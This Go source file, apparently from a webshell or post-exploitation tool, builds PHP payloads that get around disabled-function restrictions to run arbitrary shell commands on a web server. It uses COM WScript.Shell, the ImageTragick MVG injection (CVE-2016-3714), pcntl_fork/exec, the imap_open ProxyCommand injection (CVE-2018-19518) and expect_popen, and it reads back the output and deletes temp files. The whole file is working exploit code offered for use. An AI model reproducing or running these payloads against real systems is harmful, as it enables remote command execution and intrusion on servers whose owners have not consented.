package bypass

// comPayload 用 Windows 的 WScript.Shell 执行 cmd.exe；只在 COM 扩展可用时有效。
func comPayload() string {
	return "if(!class_exists('COM')){echo 'NO_COM';}else{try{" +
		"$w=new COM('WScript.Shell');" +
		"$e=$w->Exec('cmd.exe /c '.$c);" +
		"$o=$e->StdOut->ReadAll();" +
		"$o.=$e->StdErr->ReadAll();" +
		"echo $o;" +
		"}catch(Exception $e){echo 'NO_COM';}}"
}

// imageMagickPayload 构造 ImageTragick（CVE-2016-3714）MVG：
// fill 的 url(...|命令) 会被 delegate 用 shell 执行；命令输出重定向到临时文件。
func imageMagickPayload() string {
	return "if(!class_exists('Imagick')){echo 'NO_IMAGICK';}else{" +
		"$td=__asp_f('sys_get_temp_dir')?@sys_get_temp_dir():'/tmp';" +
		phpTempPath("$td", "$o") +
		"$mv=$td.'/.as'.(__asp_f('uniqid')?@uniqid():'1').'.mvg';" +
		"if($o===false){echo 'NO_TEMP';}else{" +
		"$m=\"push graphic-context\\nviewbox 0 0 640 480\\nfill 'url(https://example.com/x.jpg\\\"|\".$c.\" > \".$o.\" 2>&1;echo " + imagickOKMarker + " >> \".$o.\"\\\")'\\npop graphic-context\\n\";" +
		phpWriteFile("$mv", "$m") +
		"try{$im=new Imagick();$im->readImage('mvg:'.$mv);$im->clear();}catch(Exception $e){}" +
		phpReadFile("$o", "$out") +
		"if($out===false){echo 'NO_IMAGICK';}else{" +
		"$p=strrpos($out,'" + imagickOKMarker + "');" +
		"if($p===false){echo 'NO_IMAGICK';}else{echo substr($out,0,$p);}}" +
		"if(__asp_f('unlink')){@unlink($o);@unlink($mv);}" +
		"}}"
}

// pcntlPayload 用 pcntl_fork + pcntl_exec 启动 /bin/sh 执行命令：
// 子进程 exec 后父进程 waitpid，命令输出与成功标记写入临时文件后再读回。
// pcntl_exec 单独可用时不能直接用（会顶替当前 PHP 进程，响应无法取回输出）。
func pcntlPayload() string {
	return "if(!__asp_f('pcntl_fork')||!__asp_f('pcntl_exec')||!__asp_f('pcntl_waitpid')){echo 'NO_PCNTL';}else{" +
		"$td=__asp_f('sys_get_temp_dir')?@sys_get_temp_dir():'/tmp';" +
		phpTempPath("$td", "$o") +
		"if($o===false){echo 'NO_TEMP';}else{" +
		"$__pid=@pcntl_fork();" +
		"if($__pid===-1){echo 'NO_PCNTL';}elseif($__pid===0){" +
		"@pcntl_exec('/bin/sh',array('-c','{ '.$c.' ; } > '.$o.' 2>&1;echo " + pcntlOKMarker + " >> '.$o));" +
		"exit(0);" +
		"}else{" +
		"@pcntl_waitpid($__pid,$__st);" +
		phpReadFile("$o", "$out") +
		"if($out===false){echo 'NO_PCNTL';}else{" +
		"$p=strrpos($out,'" + pcntlOKMarker + "');" +
		"if($p===false){echo 'NO_PCNTL';}else{echo substr($out,0,$p);}}" +
		"if(__asp_f('unlink')){@unlink($o);}" +
		"}}}"
}

// imapPayload 利用 CVE-2018-19518：imap_open 的 mailbox 未过滤，注入
// -oProxyCommand 让底层 ssh 执行 base64 还原后的命令；输出写入临时文件。
func imapPayload() string {
	return "if(!__asp_f('imap_open')||!__asp_f('base64_encode')){echo 'NO_IMAP';}else{" +
		"$__rsh='';if(__asp_f('ini_get')){$__rsh=strtolower(trim((string)@ini_get('imap.enable_insecure_rsh')));}" +
		"if($__rsh==='0'||$__rsh==='off'||$__rsh==='false'||$__rsh==='no'){echo 'NO_IMAP_RSH';}else{" +
		"$td=__asp_f('sys_get_temp_dir')?@sys_get_temp_dir():'/tmp';" +
		phpTempPath("$td", "$o") +
		"if($o===false){echo 'NO_TEMP';}else{" +
		"$__cmd='{ '.$c.' ; } > '.$o.' 2>&1;echo " + imapOKMarker + " >> '.$o;" +
		"$__b=@base64_encode($__cmd);" +
		"$__srv='x -oProxyCommand=echo'.\"\\t\".$__b.'|base64'.\"\\t\".'-d|sh';" +
		"try{@imap_open('{'.$__srv.':143/imap}INBOX','','',0,1);}catch(Throwable $e){}" +
		phpReadFile("$o", "$out") +
		"if($out===false){echo 'NO_IMAP';}else{" +
		"$p=strrpos($out,'" + imapOKMarker + "');" +
		"if($p===false){echo 'NO_IMAP';}else{echo substr($out,0,$p);}}" +
		"if(__asp_f('unlink')){@unlink($o);}" +
		"}}}"
}

// expectPayload 用 expect_popen 在 PTY 中执行命令；输出流直接读回，不依赖 system/popen。
func expectPayload() string {
	return "if(!__asp_f('expect_popen')){echo 'NO_EXPECT';}else{" +
		"$__h=@expect_popen('{ '.$c.' ; } 2>&1;echo " + expectOKMarker + "');" +
		"if(!$__h){echo 'NO_EXPECT';}else{" +
		"$__o='';" +
		"if(__asp_f('stream_get_contents')){$__o=@stream_get_contents($__h);}" +
		"elseif(__asp_f('fread')&&__asp_f('feof')){while(!@feof($__h)){$__o.=@fread($__h,8192);}}" +
		"if(__asp_f('fclose')){@fclose($__h);}" +
		"$__p=strrpos($__o,'" + expectOKMarker + "');" +
		"if($__p===false){echo 'NO_EXPECT';}else{echo substr($__o,0,$__p);}" +
		"}}"
}
